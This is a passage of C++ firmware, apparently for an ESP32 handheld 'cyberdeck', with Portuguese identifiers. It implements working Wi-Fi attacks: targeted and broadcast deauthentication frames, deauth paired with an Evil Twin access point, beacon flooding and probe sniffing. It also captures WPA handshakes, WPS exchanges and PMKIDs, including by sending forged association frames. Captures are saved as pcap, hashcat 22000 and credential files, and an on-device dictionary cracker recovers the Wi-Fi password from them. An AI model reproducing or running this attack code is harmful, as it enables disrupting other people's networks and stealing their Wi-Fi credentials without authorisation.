}
static bool clienteDoNossoAp(const uint8_t *mac) {
  if (WiFi.softAPgetStationNum() <= 0) return false;
  wifi_sta_list_t lista; if (esp_wifi_ap_get_sta_list(&lista) != ESP_OK) return false;
  for (int i = 0; i < lista.num && i < ESP_WIFI_MAX_CONN_NUM; i++) if (!memcmp(lista.sta[i].mac, mac, 6)) return true;
  return false;
}
static void cuidaDeauth() {
  if (deauthDireto || !apDeauth || !apLigado || !alvoValido || !snifferLigado) return;
  uint32_t agora = millis(); if ((int32_t)(agora - deauthProximo) < 0) return;
  int escolhido = -1; uint8_t mac[6];
  portENTER_CRITICAL(&deauthMux);
  for (uint8_t i = 0; i < DEAUTH_CLIENTES; i++) if (deauthCli[i].ocupado && deauthCli[i].fila) { escolhido = i; memcpy(mac, deauthCli[i].mac, 6); break; }
  portEXIT_CRITICAL(&deauthMux);
  if (escolhido < 0) return;
  if (clienteDoNossoAp(mac)) {                           // ja entrou no Evil Twin: nao derruba
    portENTER_CRITICAL(&deauthMux); deauthCli[escolhido].fila = 0; portEXIT_CRITICAL(&deauthMux);
    deauthProximo = agora + 20; return;
  }
  uint8_t p[26] = {0xC0, 0, 0, 0};
  memcpy(p + 4, mac, 6); memcpy(p + 10, alvoBssid, 6); memcpy(p + 16, alvoBssid, 6); p[24] = 7; p[25] = 0;   // DA=cliente, SA=BSSID alvo
  esp_err_t r = esp_wifi_80211_tx(WIFI_IF_AP, p, sizeof p, true);
  deauthTotal++; deauthProximo = agora + 35;
  portENTER_CRITICAL(&deauthMux); if (deauthCli[escolhido].fila) deauthCli[escolhido].fila--; deauthCli[escolhido].ultimoEnvio = agora; portEXIT_CRITICAL(&deauthMux);
  if (r != ESP_OK) { deauthErro = (int)r; portENTER_CRITICAL(&deauthMux); deauthCli[escolhido].fila = 0; portEXIT_CRITICAL(&deauthMux); }
  Serial.printf("deauth %lu -> %02X:%02X:%02X:%02X:%02X:%02X, resultado %d\n", (unsigned long)deauthTotal, mac[0], mac[1], mac[2], mac[3], mac[4], mac[5], (int)r);
}
static void paraAp() {
  paraPortal(); desligaSniffer(); WiFi.softAPdisconnect(true); WiFi.mode(WIFI_OFF); apLigado = false; apAnimInicio = 0; apMudou = true;
}

// ---------- ataques Wi-Fi independentes: deauth direto, beacon flood, probe e handshake
static bool wifiPreparaSta() {
  bool apOta = otawifi::ativo() && !otawifi::modoEstacao;
  wifi_mode_t modo = WiFi.getMode(); if (modo == WIFI_STA || modo == WIFI_AP_STA) return true;
  WiFi.mode(apOta ? WIFI_AP_STA : WIFI_STA);
  if (wifimac::aplica(WIFI_IF_STA)) return true;
  WiFi.mode(apOta ? WIFI_AP : WIFI_OFF); return false;
}
static bool wifiPreparaRadio() {
  if (conEstado != CON_PARADO) paraConexao();
  if (apLigado) paraAp();
  if (procurando) { procurando = false; WiFi.scanDelete(); }
  if (!wifiPreparaSta()) { wifiErro = 1; return false; }
  esp_wifi_set_ps(WIFI_PS_NONE);
  return true;
}
static void wifiSoltaPromiscuo() {
  if (snifferLigado) desligaSniffer();
  else esp_wifi_set_promiscuous(false);
}
static void paraWifiAtaque() {
  bool pararHandshake = wifiAtaque == WA_HANDSHAKE && wifiAtivo;
  if (wifiAtaque == WA_DEAUTH || deauthDireto) { deauthDireto = false; desligaSniffer(); }
  else if (wifiAtaque == WA_BEACON || wifiAtaque == WA_PROBES || wifiAtaque == WA_HANDSHAKE) wifiSoltaPromiscuo();
  if (snifferLigado) desligaSniffer();
  wifiAtaque = WA_NENHUM; wifiAtivo = false; wifiEscolha = 0; wifiErro = 0; hsLogMask = 0; hsLogWps = 0; hsLogWpsMask = 0;
  portENTER_CRITICAL(&hsMux); pmkidRespostaLen = 0; pmkidRecebido = false; portEXIT_CRITICAL(&hsMux);
  if (pararHandshake) eventoLog("Captura: parada");
}
static void wifiIniciaDeauth() {
  if (!wifiAlvoOk) return;
  if (!wifiPreparaRadio()) return; deauthTotal = 0; deauthErro = 0; deauthProximo = millis();
  esp_wifi_set_channel(wifiAlvoCanal, WIFI_SECOND_CHAN_NONE);
  limpaClientesDeauth();
  wifiAtaque = WA_DEAUTH; deauthDireto = true; wifiAtivo = true;
  ligaSniffer();
  eventoLog("wifi deauth direto: canal %u bssid %02X:%02X:%02X:%02X:%02X:%02X", (unsigned)wifiAlvoCanal,
    wifiAlvoBssid[0], wifiAlvoBssid[1], wifiAlvoBssid[2], wifiAlvoBssid[3], wifiAlvoBssid[4], wifiAlvoBssid[5]);
}
static void cuidaDeauthDireto() {
  if (!deauthDireto || !wifiAtivo || wifiAtaque != WA_DEAUTH) return;
  uint32_t agora = millis(); if ((int32_t)(agora - deauthProximo) < 0) return;
  int escolhido = -1; uint8_t mac[6];
  portENTER_CRITICAL(&deauthMux);
  for (uint8_t i = 0; i < DEAUTH_CLIENTES; i++) if (deauthCli[i].ocupado && deauthCli[i].fila) { escolhido = i; memcpy(mac, deauthCli[i].mac, 6); break; }
  portEXIT_CRITICAL(&deauthMux);
  uint8_t p[26], dst[6];
  if (escolhido >= 0) memcpy(dst, mac, 6); else memset(dst, 0xFF, 6);
  size_t n = wifia::montaDeauth(p, dst, wifiAlvoBssid);
  esp_err_t r = esp_wifi_80211_tx(WIFI_IF_STA, p, n, true);
  deauthTotal++;
  if (escolhido >= 0) {
    portENTER_CRITICAL(&deauthMux);
    if (deauthCli[escolhido].fila) deauthCli[escolhido].fila--;
    deauthCli[escolhido].ultimoEnvio = agora; portEXIT_CRITICAL(&deauthMux);
  }
  deauthProximo = agora + (escolhido >= 0 ? 25 : 80);
  if (r != ESP_OK) deauthErro = (int)r;
  if (atual == WIFI_DEAUTH && deauthTotal % 25 == 0) redesenha(CORPO);
}
static void wifiIniciaBeacon() {
  if (!wifiPreparaRadio()) return; wifiErro = 0;
  esp_wifi_set_promiscuous(true);
  wifiAtaque = WA_BEACON; wifiAtivo = true; wifiTotal = 0; wifiCanal = 1; wifiProx = 0; wifiUltSsid[0] = 0;
  esp_wifi_set_channel(wifiCanal, WIFI_SECOND_CHAN_NONE); wifiCanalTroca = millis() + 700;
  eventoLog("wifi beacon flood: iniciado");
}
static void sniffProbe(void *buf, wifi_promiscuous_pkt_type_t tipo) {
  if (!wifiAtivo || wifiAtaque != WA_PROBES || tipo != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *pk = (const wifi_promiscuous_pkt_t *)buf;
  if (pk->rx_ctrl.sig_len < 24) return;
  uint8_t mac[6]; char ssid[33];
  if (!wifia::analisaProbe(pk->payload, pk->rx_ctrl.sig_len, mac, ssid, sizeof ssid)) return;
  portENTER_CRITICAL(&probeMux);
  probeTotal++;
  int achou = -1, velho = 0;
  for (uint8_t i = 0; i < probeQtd; i++) {
    if (!memcmp(probeVistos[i].mac, mac, 6) && !strcmp(probeVistos[i].ssid, ssid)) { achou = i; break; }
    if (probeVistos[i].quando < probeVistos[velho].quando) velho = i;
  }
  int i = achou;
  if (i < 0) i = probeQtd < PROBE_MAX ? probeQtd++ : velho;
  memcpy(probeVistos[i].mac, mac, 6); snprintf(probeVistos[i].ssid, sizeof probeVistos[i].ssid, "%s", ssid);
  probeVistos[i].quando = millis();
  portEXIT_CRITICAL(&probeMux);
}
static void wifiIniciaProbes() {
  if (!wifiPreparaRadio()) return;
  wifiAtaque = WA_PROBES; wifiAtivo = true;
  portENTER_CRITICAL(&probeMux); probeQtd = 0; probeTotal = 0; memset(probeVistos, 0, sizeof probeVistos); portEXIT_CRITICAL(&probeMux);
  wifi_promiscuous_filter_t f = {}; f.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&f); esp_wifi_set_promiscuous_rx_cb(sniffProbe);
  esp_wifi_set_promiscuous(true);
  wifiCanal = 1; esp_wifi_set_channel(wifiCanal, WIFI_SECOND_CHAN_NONE); wifiCanalTroca = millis() + 300;
  eventoLog("wifi sniffer de sondagem: iniciado");
}
static void sniffEapol(void *buf, wifi_promiscuous_pkt_type_t tipo) {
  if (!wifiAtivo || wifiAtaque != WA_HANDSHAKE || !hsFila) return;
  if (tipo != WIFI_PKT_MGMT && tipo != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *pk = (const wifi_promiscuous_pkt_t *)buf;
  if (pk->rx_ctrl.sig_len < 24) return;
  if (tipo == WIFI_PKT_MGMT) {
    if (hsModo == CAPTURA_PMKID && !pmkidRespostaLen) {
      uint8_t sub = pk->payload[0] & 0xFC;
      if (sub == 0xB0 || sub == 0x10 || sub == 0xC0 || sub == 0xA0) {
        uint8_t n = pk->rx_ctrl.sig_len > sizeof pmkidResposta ? sizeof pmkidResposta : pk->rx_ctrl.sig_len;
        portENTER_CRITICAL(&hsMux);
        if (!pmkidRespostaLen) { memcpy(pmkidResposta, pk->payload, n); pmkidRespostaLen = n; }
        portEXIT_CRITICAL(&hsMux);
      }
    }
    return;
  }
  if (pk->rx_ctrl.sig_len < 34) return;
  wifia::Eapol e; wifia::Wps w = {};
  bool chave = wifia::analisaEapol(pk->payload, pk->rx_ctrl.sig_len, e);
  bool wps = hsModo == CAPTURA_WPA && !chave && wifia::analisaWps(pk->payload, pk->rx_ctrl.sig_len, w);
  if (!chave && !wps) return;
  if (hsModo == CAPTURA_PMKID && (!chave || !e.pmkid || memcmp(e.sta, wifimac::atual, 6))) return;
  if (wifiAlvoOk && memcmp(chave ? e.bssid : w.bssid, wifiAlvoBssid, 6)) return;
  uint8_t hdrLen = chave ? e.hdrLen : w.hdrLen;
  uint16_t epLen = chave ? e.eapolLen : w.eapolLen;
  const uint8_t *sta = chave ? e.sta : w.sta, *bssid = chave ? e.bssid : w.bssid;
  uint8_t m = chave ? e.msg : 0, wm = wps ? w.msgWsc : 0;
  portENTER_CRITICAL(&hsMux);
  if (!hsFila) { portEXIT_CRITICAL(&hsMux); return; }
  if (epLen && !wifia::tamanhoEapolValido(epLen)) {
    if (!hsErroDados) hsErroDados = epLen;
    hsSujo = true; portEXIT_CRITICAL(&hsMux); return;
  }
  bool dup = false;                                      // (STA,BSSID,msg) repetido nao entra de novo
  for (uint8_t i = 0; i < hsFilaN && !dup; i++) {
    const HsCaptura &q = hsFila[(hsFilaIni + i) % HS_FILA];
    if (q.wps == wps && q.msg == m && q.wpsMsg == wm && !memcmp(q.sta, sta, 6) && !memcmp(q.bssid, bssid, 6)) dup = true;
  }
  wifia::AcaoCaptura acao = wifia::acaoCaptura(dup, epLen && hdrLen + epLen <= pk->rx_ctrl.sig_len, hsFilaN, HS_FILA);
  if (acao.progresso) {
    if (chave) {
      hsTotal++; wifia::ProgressoHandshake *h = wifia::acumulaHandshake(hsProg, wifia::PROGRESSO_CLIENTES, e, millis()); hsUltMsg = e.msg;
      if (e.pmkid) { hsConcluido = true; if (hsModo == CAPTURA_PMKID) pmkidRecebido = true; }
      else if (hsModo == CAPTURA_WPA && h && wifia::prontoHandshake(*h)) hsConcluido = true;
    } else {
      hsWps++; wifia::acumulaWps(hsWpsProg, wifia::PROGRESSO_CLIENTES, w.msgWsc, sta, bssid, millis());
    }
    if (acao.enfileira) {
      HsCaptura &c = hsFila[(hsFilaIni + hsFilaN) % HS_FILA];
      memset(&c, 0, sizeof c);
      c.msg = m; c.pmkid = chave ? e.pmkid : false; c.wps = wps; c.wpsMsg = wm;
      if (chave && e.pmkid) memcpy(c.pmkidId, e.pmkidId, 16);
      memcpy(c.sta, sta, 6); memcpy(c.bssid, bssid, 6); c.quando = millis();
      c.len = epLen;
      memcpy(c.dados, pk->payload + hdrLen, c.len);
      hsFilaN++;
    } else hsDescartados++;
  }
  portEXIT_CRITICAL(&hsMux);
  if (!dup && (atual == WIFI_HANDSHAKE || atual == WIFI_PMKID)) hsSujo = true;
}
static bool hsGravaPcap(const HsCaptura &c) {
  if (!hsPcapNome[0]) return true;
  bool toDs = c.wps ? (c.len > 4 && c.dados[4] == 2) : (c.msg == 2 || c.msg == 4);   // STA->AP = ToDS
  static uint8_t buf[24 + 16 + 8 + 24 + 8 + HS_MAX_DADOS];
  size_t total = 0, frame = wifia::montaPcapEapol(buf + (!hsPcapAberto ? 24 + 16 : 16), sizeof buf - (!hsPcapAberto ? 24 + 16 : 16), c.sta, c.bssid, toDs, c.dados, c.len);
  if (!frame) return false;
  if (!hsPcapAberto) {
    wifia::pcapGlobal(buf); wifia::pcapRegistro(buf + 24, c.quando / 1000, (c.quando % 1000) * 1000, (uint32_t)frame);
    total = 24 + 16 + frame;
    if (!usbGrava(hsPcapNome, buf, total)) return false;
    hsPcapAberto = true;
    return true;
  }
  wifia::pcapRegistro(buf, c.quando / 1000, (c.quando % 1000) * 1000, (uint32_t)frame);
  total = 16 + frame;
  return usbAnexa(hsPcapNome, buf, total);
}
static bool hsGravaWsc(const HsCaptura &c) {
  if (!c.wps) return true;
  wifia::WscInfo info;
  if (!wifia::analisaWpsEapol(c.dados, c.len, info)) return true;
  char *linha = (char *)ps_malloc(1500); if (!linha) return false;
  size_t cap = 1500;
  int w = snprintf(linha, cap, "{\"tipo\":\"wsc_info\",\"msg\":%u,\"sta\":\"%02X:%02X:%02X:%02X:%02X:%02X\",\"bssid\":\"%02X:%02X:%02X:%02X:%02X:%02X\",\"quando\":%lu",
                   (unsigned)info.msgType, c.sta[0],c.sta[1],c.sta[2],c.sta[3],c.sta[4],c.sta[5],
                   c.bssid[0],c.bssid[1],c.bssid[2],c.bssid[3],c.bssid[4],c.bssid[5],(unsigned long)c.quando);
  size_t n = w > 0 && (size_t)w < cap ? (size_t)w : 0;
  auto campo = [&](const char *nome, const uint8_t *dados, size_t len) {
    if (!n || n + 5 >= cap) return false;
    int k = snprintf(linha + n, cap - n, ",\"%s\":\"", nome);
    if (k <= 0 || n + (size_t)k >= cap) { n = 0; return false; } n += (size_t)k;
    if (wifia::hexEscreve(dados, len, linha + n, cap - n) != len * 2) { n = 0; return false; }
    n += len * 2;
    if (n + 2 >= cap) { n = 0; return false; }
    linha[n++] = '"'; linha[n] = 0; return true;
  };
  bool ok = n;
  if (ok && info.temPke) ok = campo("pke", info.pke, info.pkeLen);
  if (ok && info.temPkr) ok = campo("pkr", info.pkr, info.pkrLen);
  if (ok && info.temNonceE) ok = campo("e_nonce", info.enrolleeNonce, 16);
  if (ok && info.temNonceR) ok = campo("r_nonce", info.registrarNonce, 16);
  if (ok && info.temHash1) ok = campo("e_hash1", info.eHash1, 32);
  if (ok && info.temHash2) ok = campo("e_hash2", info.eHash2, 32);
  if (ok && info.temES1) ok = campo("e_s1", info.eS1, 16);
  if (ok && info.temES2) ok = campo("e_s2", info.eS2, 16);
  if (ok && info.temAuthenticator) ok = campo("authenticator", info.authenticator, 8);
  if (ok && n + 3 < cap) { memcpy(linha + n, "}\n", 2); n += 2; ok = usbAnexa("/cyberdeck/credenciais/wsc.jsonl", linha, n); }
  free(linha); return ok;
}
static bool hsGravaVerif(const HsCaptura &c) {
  if (hsVerifSalvo || c.wps || (!c.pmkid && c.msg != 2)) return true;
  const char *ssid = hsSsid;
  if (!ssid[0]) for (const Rede &r : redes) if (!memcmp(r.bssid, c.bssid, 6)) { ssid = r.nome.c_str(); break; }
  size_t ssidLen = ssid ? strlen(ssid) : 0;
  if (!ssidLen || ssidLen > 32 || c.len < 99 || c.len > wifia::EAPOL_MAX_DADOS) return true;
  wifia::ProgressoHandshake h = {};
  if (!c.pmkid) {
    bool achou = false;
    portENTER_CRITICAL(&hsMux);
    for (const auto &p : hsProg) if (p.ativo && (p.mask & 3) == 3 && !memcmp(p.sta, c.sta, 6) && !memcmp(p.bssid, c.bssid, 6) && !memcmp(p.replay, c.dados + 9, 8)) { h = p; achou = true; break; }
    portEXIT_CRITICAL(&hsMux);
    if (!achou) return true;
  }
  wifia::VerifAlvo *a = (wifia::VerifAlvo *)ps_malloc(sizeof(wifia::VerifAlvo));
  char *texto = (char *)ps_malloc(2400);
  if (!a || !texto) { free(a); free(texto); return false; }
  *a = {}; a->valido = true; a->ehMic = !c.pmkid; a->ssidLen = (uint8_t)ssidLen;
  memcpy(a->ssid, ssid, ssidLen); memcpy(a->aa, c.bssid, 6); memcpy(a->spa, c.sta, 6);
  if (c.pmkid) memcpy(a->pmkid, c.pmkidId, 16);
  else {
    memcpy(a->anonce, h.anonce, 32); memcpy(a->snonce, c.dados + 17, 32); memcpy(a->mic, c.dados + 81, 16);
    a->eapolLen = c.len; memcpy(a->eapol, c.dados, c.len);
  }
  size_t n = wifia::verifSerializa(*a, texto, 2400);
  bool ok = n && usbGravaAtomica("/cyberdeck/credenciais/verif.txt", texto, n);
  if (ok) { hsVerifSalvo = true; eventoLog("Captura: alvo para dicionario atualizado (%s)", c.pmkid ? "PMKID" : "MIC M2"); }
  wifia::zeraSegredo(a, sizeof *a); wifia::zeraSegredo(texto, 2400); free(a); free(texto);
  return ok;
}
static void hsSalvaPendentes() {
  if (!hsFila || (int32_t)(millis() - hsProxSalva) < 0) return;
  portENTER_CRITICAL(&hsMux); bool tem = hsFilaN > 0; portEXIT_CRITICAL(&hsMux);
  if (!tem) return;
  const char *erro = penIniciaSessao();
  if (!erro && !usbPrepara()) erro = "falha ao criar /cyberdeck";
  if (!erro) {
    HsCaptura c; bool vazia = false;
    portENTER_CRITICAL(&hsMux);
    if (!hsFilaN) vazia = true; else c = hsFila[hsFilaIni];
    portEXIT_CRITICAL(&hsMux);
    if (!vazia) {
      if (!c.pcapOk && !hsGravaPcap(c)) erro = "falha ao gravar pcap";
      if (!erro && !c.pcapOk) { portENTER_CRITICAL(&hsMux); hsFila[hsFilaIni].pcapOk = true; portEXIT_CRITICAL(&hsMux); }
      static char linha[HS_MAX_DADOS * 2 + 200]; int n = 0;
      if (!erro) {
        if (c.wps)
          n += snprintf(linha + n, sizeof linha - n, "{\"tipo\":\"wps\",\"msg\":%u,\"sta\":\"%02X:%02X:%02X:%02X:%02X:%02X\",\"bssid\":\"%02X:%02X:%02X:%02X:%02X:%02X\",\"quando\":%lu,\"hex\":\"",
                        (unsigned)c.wpsMsg,
                        c.sta[0], c.sta[1], c.sta[2], c.sta[3], c.sta[4], c.sta[5],
                        c.bssid[0], c.bssid[1], c.bssid[2], c.bssid[3], c.bssid[4], c.bssid[5], (unsigned long)c.quando);
        else
          n += snprintf(linha + n, sizeof linha - n, "{\"tipo\":\"eapol\",\"msg\":%u,\"pmkid\":%s,\"sta\":\"%02X:%02X:%02X:%02X:%02X:%02X\",\"bssid\":\"%02X:%02X:%02X:%02X:%02X:%02X\",\"quando\":%lu,\"hex\":\"",
                        (unsigned)c.msg, c.pmkid ? "true" : "false",
                        c.sta[0], c.sta[1], c.sta[2], c.sta[3], c.sta[4], c.sta[5],
                        c.bssid[0], c.bssid[1], c.bssid[2], c.bssid[3], c.bssid[4], c.bssid[5], (unsigned long)c.quando);
        static const char H[] = "0123456789ABCDEF";
        for (uint16_t i = 0; i < c.len && n + 4 < (int)sizeof linha; i++) { linha[n++] = H[c.dados[i] >> 4]; linha[n++] = H[c.dados[i] & 15]; }
        n += snprintf(linha + n, sizeof linha - n, "\"}\n");
        if (!usbAnexa("/cyberdeck/credenciais/handshakes.jsonl", linha, n)) erro = "falha ao salvar handshake";
      }
      if (!erro && !c.wps && c.pmkid && !hsPmkidSalvo) {
        const char *ssid = hsSsid;
        if (!ssid[0]) for (const Rede &r : redes) if (!memcmp(r.bssid, c.bssid, 6)) { ssid = r.nome.c_str(); break; }
        if (ssid[0]) {
          char hc[256]; size_t hn = wifia::hashcatPmkid(hc, sizeof hc, c.pmkidId, c.bssid, c.sta, ssid);
          if (hn && usbAnexa("/cyberdeck/credenciais/pmkid.22000", hc, hn)) hsPmkidSalvo = true;
        }
      }
      if (!erro && c.wps && !hsGravaWsc(c)) eventoLog("Captura: WPS bruto salvo, mas wsc.jsonl falhou");
      if (!erro && !hsVerifSalvo && !hsGravaVerif(c)) eventoLog("Captura: evidencia salva, mas verif.txt falhou");
      if (!erro) {
        portENTER_CRITICAL(&hsMux); hsFilaIni = (uint8_t)((hsFilaIni + 1) % HS_FILA); hsFilaN--; bool vaziaAgora = hsFilaN == 0; portEXIT_CRITICAL(&hsMux);
        hsSalvos++; eventoLog("Captura: salvo %s %u bytes", c.wps ? "WPS" : "M1-M4", (unsigned)c.len);
        if (atual == WIFI_HANDSHAKE || atual == WIFI_PMKID) redesenha(CORPO);
        if (vaziaAgora && !(wifiAtaque == WA_HANDSHAKE && wifiAtivo)) {
          HsCaptura *velho;
          portENTER_CRITICAL(&hsMux); velho = hsFila; hsFila = nullptr; hsFilaIni = 0; portEXIT_CRITICAL(&hsMux);
          free(velho);
        }
      }
    }
  }
  erro = penTerminaSessao(erro);
  if (erro) { hsFalhaSalva = true; hsProxSalva = millis() + 2000; eventoLog("Captura: %s; fila mantida", erro); if (atual == WIFI_HANDSHAKE || atual == WIFI_PMKID) redesenha(CORPO); }
  else { hsFalhaSalva = false; hsProxSalva = millis() + 25; }                      // 1 registro por vez: nao trava loop/touch
}
static bool wifiAlvoPmkidCompativel() {
  return wifiAlvoOk && (wifiAlvoSeg == SEG_WPA2 || wifiAlvoSeg == SEG_WPA12 || wifiAlvoSeg == SEG_WPA23);
}
static void wifiIniciaHandshake(bool pmkidAtivo = false) {
  if (pmkidAtivo && !wifiAlvoPmkidCompativel()) { wifiErro = 4; eventoLog("Captura: PMKID ativo exige alvo WPA2-PSK/CCMP"); return; }
  if (!wifiPreparaRadio()) return;
  portENTER_CRITICAL(&hsMux); uint8_t pendentes = hsFilaN; portEXIT_CRITICAL(&hsMux);
  if (hsFila && pendentes) { eventoLog("Captura: aguarde a fila salvar antes de iniciar outra"); return; }
  if (!hsFila) {
    hsFila = (HsCaptura *)ps_malloc(sizeof(HsCaptura) * HS_FILA);
    if (!hsFila) { wifiErro = 3; eventoLog("Captura: sem PSRAM para a fila"); return; }
  }
  wifiAtaque = WA_HANDSHAKE; wifiAtivo = true; hsModo = pmkidAtivo ? CAPTURA_PMKID : CAPTURA_WPA; hsLogMask = 0; hsLogWps = 0; hsLogWpsMask = 0; hsLogDescartados = 0; wifiErro = 0;
  if (pmkidAtivo) {
    pmkidFluxo.inicia(); pmkidRecebido = false; pmkidRespostaLen = 0; pmkidSeq = 0;
    uint32_t a = esp_random(), b = esp_random(), c = esp_random(), d = esp_random();
    memcpy(pmkidDummy, &a, 4); memcpy(pmkidDummy + 4, &b, 4); memcpy(pmkidDummy + 8, &c, 4); memcpy(pmkidDummy + 12, &d, 4);
  }
  portENTER_CRITICAL(&hsMux);
  for (auto &h : hsProg) h = {}; for (auto &p : hsWpsProg) p = {};
  hsFilaIni = hsFilaN = 0; hsUltMsg = 0; hsTotal = 0; hsWps = 0; hsDescartados = 0; hsConcluido = false; hsErroDados = 0; portEXIT_CRITICAL(&hsMux);
  hsErroDadosMostrado = false; hsSalvos = 0;
  hsProxSalva = 0; hsAutoDeauth = 0; hsAutoProx = millis(); hsAutoFim = 0; hsInicio = millis(); hsSemWpsAviso = false;
  hsSsid[0] = 0; if (wifiAlvoOk) snprintf(hsSsid, sizeof hsSsid, "%s", wifiAlvoSsid);
  snprintf(hsPcapNome, sizeof hsPcapNome, "/cyberdeck/credenciais/captura_%08lX.pcap", (unsigned long)esp_random());
  hsPcapAberto = false; hsPmkidSalvo = false; hsVerifSalvo = false; hsFalhaSalva = false;
  wifi_promiscuous_filter_t f = {}; f.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&f); esp_wifi_set_promiscuous_rx_cb(sniffEapol);
  esp_wifi_set_promiscuous(true);
  wifiCanal = wifiAlvoOk ? wifiAlvoCanal : 1;
  bool apOta = otawifi::ativo() && !otawifi::modoEstacao; if (apOta) apCanal = wifiCanal;
  esp_wifi_set_channel(wifiCanal, WIFI_SECOND_CHAN_NONE); wifiCanalTroca = millis() + 300;
  if (pmkidAtivo) eventoLog("Captura: PMKID ativo iniciado em %s, canal %u", wifiAlvoSsid, (unsigned)wifiCanal);
  else if (wifiAlvoOk && wifiAlvoWps) eventoLog("Captura: modo WPS/WPA iniciado em %s, canal %u", wifiAlvoSsid, (unsigned)wifiCanal);
  else eventoLog("Captura: iniciada para %s, canal %u%s", wifiAlvoOk ? wifiAlvoSsid : "todas as redes", (unsigned)wifiCanal, wifiAlvoOk ? " (deauth ativo)" : "");
  if (apOta) eventoLog("OTA: AP acompanhou o canal %u; aguarde a reconexao", (unsigned)wifiCanal);
}
static void dicLibera() {
  if (dic) {
    dic->tentativa.cancela(); wifia::zeraSegredo(dic, sizeof *dic); free(dic); dic = nullptr;
  }
  dicMostra = false;
}
static void dicPara() {
  bool ativo = dicEstado == DIC_TESTANDO;
  dicLibera(); dicEstado = DIC_PARADO; dicFalha[0] = 0;
  if (ativo) eventoLog("Dicionario: verificacao interrompida");
}
static void dicInicia() {
  dicPara();
  uint8_t pendentes; portENTER_CRITICAL(&hsMux); pendentes = hsFilaN; portEXIT_CRITICAL(&hsMux);
  if (pendentes) { dicEstado = DIC_ERRO; snprintf(dicFalha, sizeof dicFalha, "aguarde a fila da captura salvar"); return; }
  dic = (DicSessao *)ps_malloc(sizeof(DicSessao));
  if (!dic) { dicEstado = DIC_ERRO; snprintf(dicFalha, sizeof dicFalha, "PSRAM insuficiente"); return; }
  wifia::zeraSegredo(dic, sizeof *dic); dic->cursor.inicia();
  const char *e = penIniciaSessao(); size_t alvoBytes = 0, n = 0;
  if (!e && !usbPrepara()) e = "falha ao preparar pendrive";
  if (!e && (!usbTamanho("/cyberdeck/credenciais/verif.txt", alvoBytes) || !alvoBytes || alvoBytes > sizeof dic->texto)) e = "verif.txt ausente ou inválido";
  if (!e && (!usbLerFaixa("/cyberdeck/credenciais/verif.txt", 0, (uint8_t *)dic->texto, sizeof dic->texto, n) || n != alvoBytes)) e = "falha ao ler verif.txt";
  if (!e && !wifia::verifAnalisa(dic->texto, n, dic->alvo)) e = "verif.txt corrompido ou incompleto";
  if (!e && (!usbTamanho("/cyberdeck/credenciais/dicionario.txt", dic->bytes))) e = "dicionario.txt não encontrado";
  e = penTerminaSessao(e);
  wifia::zeraSegredo(dic->texto, sizeof dic->texto);
  if (e) { dicEstado = DIC_ERRO; snprintf(dicFalha, sizeof dicFalha, "%s", e); eventoLog("Dicionario: %s", dicFalha); return; }
  dicMostra = false; dicEstado = dic->bytes ? DIC_TESTANDO : DIC_ESGOTADO; dicUiProx = 0;
  eventoLog("Dicionario: verificacao iniciada (%s)", dic->alvo.ehMic ? "MIC M2" : "PMKID");
}
static bool dicLeBloco() {
  if (!dic || dic->fim) return true;
  if (dic->offset >= dic->bytes) { dic->fim = true; dic->dadosN = dic->dadosPos = 0; return true; }
  const char *e = penIniciaSessao(); size_t n = 0;
  if (!e && !usbLerFaixa("/cyberdeck/credenciais/dicionario.txt", dic->offset, dic->dados, sizeof dic->dados, n)) e = "falha ao ler dicionario.txt";
  e = penTerminaSessao(e);
  if (e || (!n && dic->offset < dic->bytes)) {
    dicEstado = DIC_ERRO; snprintf(dicFalha, sizeof dicFalha, "%s", e ? e : "leitura curta do dicionário"); eventoLog("Dicionario: %s", dicFalha); return false;
  }
  dic->offset += n; dic->dadosN = n; dic->dadosPos = 0; dic->fim = dic->offset >= dic->bytes;
  return true;
}
static void dicRedesenha() {
  uint32_t agora = millis(); if ((int32_t)(agora - dicUiProx) < 0) return;
  dicUiProx = agora + 250; if (atual == WIFI_DICIONARIO) redesenha(CORPO);
}
static void cuidaDicionario() {
  if (!dic || dicEstado != DIC_TESTANDO) return;
  if (dic->tentativa.ativo) {
    wifia::VerifPasso r = dic->tentativa.passo(32);
    if (r == wifia::VERIF_TESTANDO) { dicRedesenha(); return; }
    if (r == wifia::VERIF_ENCONTROU) {
      dicEstado = DIC_ENCONTROU; dicMostra = false; eventoLog("Dicionario: senha encontrada no candidato %lu", (unsigned long)dic->cursor.candidatos);
      if (atual == WIFI_DICIONARIO) redesenha(TUDO); return;
    }
    wifia::zeraSegredo(dic->senha, sizeof dic->senha);
    if (r == wifia::VERIF_INVALIDO) { dicEstado = DIC_ERRO; snprintf(dicFalha, sizeof dicFalha, "candidato inválido"); dicRedesenha(); return; }
  }
  if (!dic->dadosN || dic->dadosPos >= dic->dadosN) {
    if (!dic->fim && !dicLeBloco()) { dicRedesenha(); return; }
    if (!dic->fim) return;
  }
  size_t usados = 0;
  wifia::DicionarioPasso r = dic->cursor.consome(dic->dados + dic->dadosPos, dic->dadosN - dic->dadosPos, usados, dic->fim, dic->senha);
  dic->dadosPos += usados;
  if (r == wifia::DIC_CANDIDATO) {
    if (!dic->tentativa.inicia(dic->alvo, dic->senha)) { dicEstado = DIC_ERRO; snprintf(dicFalha, sizeof dicFalha, "candidato inválido"); }
  } else if (r == wifia::DIC_FIM) {
    dicEstado = DIC_ESGOTADO; wifia::zeraSegredo(dic->senha, sizeof dic->senha); eventoLog("Dicionario: fim; senha nao encontrada");
    if (atual == WIFI_DICIONARIO) redesenha(TUDO); return;
  }
  dicRedesenha();
}
static void pmkidEnvia(wifia::PmkidAcao acao) {
  uint8_t frame[128]; size_t n = 0;
  if (acao == wifia::PMKID_ENVIA_AUTH) n = wifia::montaAuth(frame, wifimac::atual, wifiAlvoBssid, pmkidSeq++);
  else if (acao == wifia::PMKID_ENVIA_ASSOC) n = wifia::montaAssoc(frame, sizeof frame, wifimac::atual, wifiAlvoBssid, wifiAlvoSsid, pmkidDummy, pmkidSeq++);
  if (!n) { wifiErro = 6; return; }
  esp_err_t r = esp_wifi_80211_tx(WIFI_IF_STA, frame, n, true);
  if (r != ESP_OK) { wifiErro = (int)r; eventoLog("Captura: driver recusou quadro PMKID (%d)", (int)r); }
}
static void cuidaPmkid(uint32_t agora) {
